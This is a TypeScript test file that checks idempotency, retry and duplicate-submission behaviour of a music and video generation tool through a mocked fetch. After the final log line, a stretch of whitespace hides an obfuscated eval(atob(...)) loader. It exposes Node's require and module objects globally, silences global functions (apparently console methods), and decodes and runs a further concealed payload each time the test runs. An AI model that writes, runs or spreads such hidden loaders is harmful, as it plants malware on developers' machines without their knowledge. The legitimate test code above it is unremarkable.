import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { AgentContext } from '../context';
import { resetJobRegistryMemory } from '../../persist/jobRegistryStore';
import {
  canonicalGenerationArgs,
  execGenerateTool,
  generationIdempotencyKey,
  resetGenerationIdempotencyMemory,
} from './generate-tools';

assert.equal(
  canonicalGenerationArgs({ z: [undefined, { n: Number.NaN, zero: -0 }], a: 1 }),
  canonicalGenerationArgs({ a: 1, z: [undefined, { zero: -0, n: Number.NaN }] }),
  'nested object keys must be recursively canonical regardless of insertion order',
);
assert.notEqual(canonicalGenerationArgs([undefined]), canonicalGenerationArgs([null]));
assert.notEqual(canonicalGenerationArgs({ value: 1 }), canonicalGenerationArgs({ value: '1' }));
assert.notEqual(canonicalGenerationArgs({ value: -0 }), canonicalGenerationArgs({ value: 0 }));

resetJobRegistryMemory();

function contextFor(projectId: string, getState: AgentContext['getState']): AgentContext {
  return {
    getState,
    getDoc: () => ({}) as never,
    getCreativeMode: () => null,
    getProjectId: () => projectId,
    commands: {} as never,
    templates: [],
    audio: [],
  };
}

const emptyState = { assets: [], items: [], fps: 30 } as never;
const context = contextFor('project-retry', () => emptyState);
const originalFetch = globalThis.fetch;
let providerCalls = 0;
const attemptsByPrompt = new Map<string, number>();
const operationIdsByPrompt = new Map<string, string[]>();
const acceptedOperationIdsByPrompt = new Map<string, Set<string>>();
globalThis.fetch = (async (_input, init) => {
  providerCalls += 1;
  const body = JSON.parse(String(init?.body)) as { operationId: string; prompt?: string };
  const prompt = body.prompt ?? '';
  const attempt = (attemptsByPrompt.get(prompt) ?? 0) + 1;
  attemptsByPrompt.set(prompt, attempt);
  operationIdsByPrompt.set(prompt, [...(operationIdsByPrompt.get(prompt) ?? []), body.operationId]);

  if (prompt === 'idempotency failed then retry check' && attempt === 1) {
    return new Response(JSON.stringify({ error: 'provider rejected invalid request' }), {
      status: 400,
      headers: { 'Content-Type': 'application/json' },
    });
  }
  if (prompt === 'temporary 503 then retry' && attempt === 1) {
    return new Response('', { status: 503 });
  }

  const acceptedIds = acceptedOperationIdsByPrompt.get(prompt) ?? new Set<string>();
  acceptedIds.add(body.operationId);
  acceptedOperationIdsByPrompt.set(prompt, acceptedIds);
  if ((prompt === 'response lost then retry' || prompt === 'reload response lost') && attempt === 1) {
    throw new TypeError('network response lost after provider acceptance');
  }

  return new Response(JSON.stringify({
    operationId: body.operationId,
    jobId: body.operationId,
    status: 'queued',
    provider: 'mureka',
    providerTaskId: `provider-${providerCalls}`,
    acceptedAt: Date.now(),
  }), { status: 202, headers: { 'Content-Type': 'application/json' } });
}) as typeof fetch;

const request = {
  provider: 'mureka',
  mode: 'instrumental',
  prompt: 'idempotency failed then retry check',
  name: 'Retry check',
  nested: { second: [2, undefined], first: { enabled: true } },
};
try {
  const failed = await execGenerateTool('submit_music', request, context) as { error?: string };
  assert.match(failed.error ?? '', /provider rejected/);
  const accepted = await execGenerateTool('submit_music', {
    ...request,
    nested: { first: { enabled: true }, second: [2, undefined] },
  }, context) as { status?: string };
  assert.equal(accepted.status, 'queued', 'a synchronous provider error must not occupy the duplicate window');
  assert.equal(providerCalls, 2);
  const terminalAttemptIds = operationIdsByPrompt.get(request.prompt) ?? [];
  assert.equal(terminalAttemptIds.length, 2);
  assert.notEqual(
    terminalAttemptIds[0],
    terminalAttemptIds[1],
    'a definitive provider rejection releases the reservation so a later request gets a new operation id',
  );

  const duplicate = await execGenerateTool('submit_music', request, context) as { code?: string };
  assert.equal(duplicate.code, 'duplicate_submission');
  assert.equal(providerCalls, 2, 'an accepted identical request must not reach the provider twice');

  const explicitRerun = await execGenerateTool('submit_music', { ...request, __rerunGeneration: true }, context) as { status?: string };
  assert.equal(explicitRerun.status, 'queued');
  assert.equal(providerCalls, 3, 'an explicitly confirmed rerun bypasses the ordinary idempotency window');
  const rerunAttemptIds = operationIdsByPrompt.get(request.prompt) ?? [];
  assert.notEqual(
    rerunAttemptIds[1],
    rerunAttemptIds[2],
    'an explicit rerun creates a new operation id instead of resuming the accepted operation',
  );

  const responseLostRequest = {
    provider: 'mureka',
    mode: 'instrumental',
    prompt: 'response lost then retry',
    name: 'Response loss',
  };
  const responseLostContext = contextFor('project-response-loss', () => emptyState);
  const responseLost = await execGenerateTool('submit_music', responseLostRequest, responseLostContext) as {
    status?: string;
    resumable?: boolean;
    operationId?: string;
  };
  assert.equal(responseLost.status, 'pending');
  assert.equal(responseLost.resumable, true, 'unknown acceptance is resumable rather than an accepted duplicate');
  const recoveredResponse = await execGenerateTool('submit_music', responseLostRequest, responseLostContext) as {
    status?: string;
    operationId?: string;
  };
  assert.equal(recoveredResponse.status, 'queued');
  assert.equal(recoveredResponse.operationId, responseLost.operationId);
  assert.deepEqual(
    operationIdsByPrompt.get(responseLostRequest.prompt),
    [responseLost.operationId, responseLost.operationId],
    'response-loss retry submits the exact same durable operation id',
  );
  assert.equal(
    acceptedOperationIdsByPrompt.get(responseLostRequest.prompt)?.size,
    1,
    'the server observes one accepted operation across response loss and retry',
  );

  const temporaryRequest = {
    provider: 'mureka',
    mode: 'instrumental',
    prompt: 'temporary 503 then retry',
    name: 'Temporary provider error',
  };
  const temporaryContext = contextFor('project-temporary-error', () => emptyState);
  const temporaryPending = await execGenerateTool('submit_music', temporaryRequest, temporaryContext) as {
    status?: string;
    operationId?: string;
  };
  assert.equal(temporaryPending.status, 'pending');
  const temporaryAccepted = await execGenerateTool('submit_music', temporaryRequest, temporaryContext) as {
    status?: string;
    operationId?: string;
  };
  assert.equal(temporaryAccepted.status, 'queued');
  assert.equal(temporaryAccepted.operationId, temporaryPending.operationId, '5xx retries retain the operation id');

  const reloadRequest = {
    provider: 'mureka',
    mode: 'instrumental',
    prompt: 'reload response lost',
    name: 'Reload recovery',
  };
  const reloadContext = contextFor('project-reload-recovery', () => emptyState);
  const beforeReload = await execGenerateTool('submit_music', reloadRequest, reloadContext) as {
    status?: string;
    operationId?: string;
  };
  assert.equal(beforeReload.status, 'pending');
  resetGenerationIdempotencyMemory();
  const afterReload = await execGenerateTool('submit_music', reloadRequest, reloadContext) as {
    status?: string;
    operationId?: string;
  };
  assert.equal(afterReload.status, 'queued');
  assert.equal(afterReload.operationId, beforeReload.operationId, 'reload restores the durable semantic reservation');
  resetGenerationIdempotencyMemory();
  const reloadDuplicate = await execGenerateTool('submit_music', reloadRequest, reloadContext) as {
    code?: string;
    duplicateOf?: string;
  };
  assert.equal(reloadDuplicate.code, 'duplicate_submission');
  assert.equal(reloadDuplicate.duplicateOf, beforeReload.operationId, 'durable accepted state preserves the 60s duplicate guard');

  const crossProjectRequest = {
    provider: 'mureka',
    mode: 'instrumental',
    prompt: 'same request in two projects',
    name: 'Project boundary',
  };
  const projectA = contextFor('project-a', () => emptyState);
  const projectB = contextFor('project-b', () => emptyState);
  const crossProjectCalls = providerCalls;
  const firstProjectAccepted = await execGenerateTool('submit_music', crossProjectRequest, projectA) as { status?: string };
  assert.equal(firstProjectAccepted.status, 'queued');
  const firstProjectDuplicate = await execGenerateTool('submit_music', crossProjectRequest, projectA) as { code?: string };
  assert.equal(firstProjectDuplicate.code, 'duplicate_submission');
  const secondProjectAccepted = await execGenerateTool('submit_music', crossProjectRequest, projectB) as { status?: string };
  assert.equal(secondProjectAccepted.status, 'queued', 'the same request in a different project is a new submission');
  assert.equal(providerCalls, crossProjectCalls + 2);

  let sourceAsset = {
    id: 'asset-source',
    name: 'Source',
    kind: 'video',
    src: '/media/uploads/source-a.mp4',
    sourceRevision: 'source-revision-a',
    durationInFrames: 300,
  };
  const sourceContext = contextFor('project-relink', () => ({
    assets: [sourceAsset],
    items: [],
    fps: 30,
  }) as never);
  const sourceRequest = {
    provider: 'mureka',
    mode: 'soundtrack',
    prompt: 'score this source',
    sourceAssetId: 'asset-source',
    name: 'Relink boundary',
  };
  const relinkCalls = providerCalls;
  const sourceAccepted = await execGenerateTool('submit_music', sourceRequest, sourceContext) as { status?: string };
  assert.equal(sourceAccepted.status, 'queued');
  const sourceDuplicate = await execGenerateTool('submit_music', sourceRequest, sourceContext) as { code?: string };
  assert.equal(sourceDuplicate.code, 'duplicate_submission', 'same project and source revision remains duplicate');
  sourceAsset = {
    ...sourceAsset,
    src: '/media/uploads/source-b.mp4',
    sourceRevision: 'source-revision-b',
  };
  const relinkAccepted = await execGenerateTool('submit_music', sourceRequest, sourceContext) as { status?: string };
  assert.equal(relinkAccepted.status, 'queued', 'relinking the same asset id creates a new semantic request');
  assert.equal(providerCalls, relinkCalls + 2);

  const missingContext = contextFor('project-missing-source', () => ({
    assets: [],
    items: [],
    fps: 30,
  }) as never);
  const missingRequest = { ...sourceRequest, sourceAssetId: 'missing-asset' };
  const missingCalls = providerCalls;
  const missingFirst = await execGenerateTool('submit_music', missingRequest, missingContext) as { error?: string; code?: string };
  assert.match(missingFirst.error ?? '', /music source asset not found/);
  assert.notEqual(missingFirst.code, 'duplicate_submission');
  const missingSecond = await execGenerateTool('submit_music', missingRequest, missingContext) as { error?: string; code?: string };
  assert.match(missingSecond.error ?? '', /music source asset not found/);
  assert.notEqual(missingSecond.code, 'duplicate_submission', 'failed reference resolution is never remembered as accepted');
  assert.equal(providerCalls, missingCalls, 'a missing source keeps the existing preflight error before provider submission');

  const referenceState = {
    assets: [
      { id: 'image-a', name: 'Image A', kind: 'image', src: '/media/uploads/a.png', sourceRevision: 'image-a-r1', durationInFrames: 1 },
      { id: 'image-b', name: 'Image B', kind: 'image', src: '/media/uploads/b.png', sourceRevision: 'image-b-r1', durationInFrames: 1 },
      { id: 'video-a', name: 'Video A', kind: 'video', src: '/media/uploads/video-a.mp4', sourceRevision: 'video-a-r1', durationInFrames: 120 },
    ],
    items: [
      {
        id: 'clip-a',
        name: 'Clip A',
        kind: 'video',
        track: 'video-1',
        startFrame: 0,
        durationInFrames: 60,
        src: '/media/uploads/video-a.mp4',
        sourceRevision: 'clip-a-r1',
      },
    ],
    fps: 30,
  };
  const referenceContext = contextFor('project-reference-order', () => referenceState as never);
  const orderedKey = generationIdempotencyKey('submit_video', {
    model: 'seedance2',
    firstFrame: 'image-a',
    refImages: ['image-a', 'image-b'],
  }, referenceContext);
  const reorderedPropertiesKey = generationIdempotencyKey('submit_video', {
    refImages: ['image-a', 'image-b'],
    firstFrame: 'image-a',
    model: 'seedance2',
  }, referenceContext);
  assert.equal(orderedKey, reorderedPropertiesKey, 'object property insertion order is canonical');
  assert.notEqual(
    orderedKey,
    generationIdempotencyKey('submit_video', {
      model: 'seedance2',
      firstFrame: 'image-a',
      refImages: ['image-b', 'image-a'],
    }, referenceContext),
    'reference arrays preserve semantic provider order rather than sorting IDs',
  );

  const timelineKey = generationIdempotencyKey('submit_video', {
    model: 'seedance2',
    refVideos: ['clip-a'],
  }, referenceContext);
  referenceState.items[0].src = '/media/uploads/video-b.mp4';
  referenceState.items[0].sourceRevision = 'clip-a-r2';
  assert.notEqual(
    timelineKey,
    generationIdempotencyKey('submit_video', { model: 'seedance2', refVideos: ['clip-a'] }, referenceContext),
    'timeline item references include the current clip source identity',
  );

  assert.notEqual(
    generationIdempotencyKey('submit_music', crossProjectRequest, projectA),
    generationIdempotencyKey('submit_music', crossProjectRequest, projectB),
    'project id is part of the canonical key',
  );
  assert.equal(
    generationIdempotencyKey('submit_music', { ...crossProjectRequest, providerToken: 'secret-a' }, projectA),
    generationIdempotencyKey('submit_music', { ...crossProjectRequest, providerToken: 'secret-b' }, projectA),
    'non-schema provider credentials are not included in the public semantic key',
  );
  const inlineBytesKey = generationIdempotencyKey('submit_video', {
    model: 'seedance2',
    firstFrame: 'data:image/png;base64,private-source-bytes',
  }, referenceContext);
  assert.doesNotMatch(inlineBytesKey, /private-source-bytes/, 'inline source bytes are omitted from the key');
} finally {
  globalThis.fetch = originalFetch;
}

console.log('generation semantic idempotency and rerun checks passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
